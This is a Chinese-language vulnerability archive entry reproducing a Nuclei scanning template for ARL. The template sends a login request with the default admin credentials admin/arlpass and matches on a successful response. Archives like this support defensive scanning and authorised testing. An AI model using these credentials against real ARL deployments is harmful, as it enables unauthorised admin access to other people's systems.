---
title: 'arl-default-login: ARL Default Admin Login'
cve: ''
severity: 高危
type: ''
vendor: ''
product: ARL Default Login
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/arl/arl-default-login.yaml
biupoc_url: https://poc.biu.life/ti/DqvgFLPXzIds7JvZLcaRf2afXbGqdPZLbTQPGmrJPVfAV79yAB3Xi7zNhMde197Zx4bCLrPM4N-3ZXc
references:
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/default-logins/arl/arl-default-login.yaml
- https://s4e.io/tools/arl-default-password-scanner
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/arl/arl-default-login.yaml
- https://github.com/Aabyss-Team/ARL
- https://github.com/CCb0unce/ARL/blob/master/Readme.md
- https://medium.com/@Mu1berry/a-very-useful-asset-collection-tool-asset-reconnaissance-lighthouse-94204f093c92
- https://github.com/honmashironeko/ARL-docker
---

# arl-default-login: ARL Default Admin Login

> 数据来源：[BiuPoC](https://poc.biu.life/ti/DqvgFLPXzIds7JvZLcaRf2afXbGqdPZLbTQPGmrJPVfAV79yAB3Xi7zNhMde197Zx4bCLrPM4N-3ZXc) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：ARL Default Login
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

An ARL default admin login was discovered.

## PoC

```yaml
id: arl-default-login

info:
  name: ARL Default Admin Login
  author: pikpikcu
  severity: high
  description: An ARL default admin login was discovered.
  classification:
    cvss-metrics: CVSS:3.0/AV:N/AC:L/PR:N/UI:N/S:C/C:L/I:L/A:L
    cvss-score: 8.3
    cwe-id: CWE-522
  metadata:
    max-request: 1
  tags: arl,default-login,vuln

http:
  - raw:
      - |
        POST /api/user/login HTTP/1.1
        Host: {{Hostname}}
        Content-Type: application/json; charset=UTF-8

        {"username":"{{username}}","password":"{{password}}"}

    payloads:
      username:
        - admin
      password:
        - arlpass
    attack: pitchfork

    matchers-condition: and
    matchers:
      - type: word
        condition: and
        words:
          - '"message": "success"'
          - '"username": "admin"'
          - '"type": "login"'

      - type: status
        status:
          - 200
# digest: 490a0046304402203c77aae964609f1242fc211d8ad77fb25b24a2ccc8ccf83f9f749f79c7dd8a59022031b42a5e08f7ea9acc6232d2aefa5ec6756a8d26ce7417968d7f986ef2f5f539:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_arl-default-login-arl-default-admin-login.yaml`](../../pocs/2025/2025_arl-default-login-arl-default-admin-login.yaml)


## 参考链接

- https://github.com/runZeroInc/nuclei-templates/blob/main/http/default-logins/arl/arl-default-login.yaml
- https://s4e.io/tools/arl-default-password-scanner
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/arl/arl-default-login.yaml
- https://github.com/Aabyss-Team/ARL
- https://github.com/CCb0unce/ARL/blob/master/Readme.md
- https://medium.com/@Mu1berry/a-very-useful-asset-collection-tool-asset-reconnaissance-lighthouse-94204f093c92
- https://github.com/honmashironeko/ARL-docker
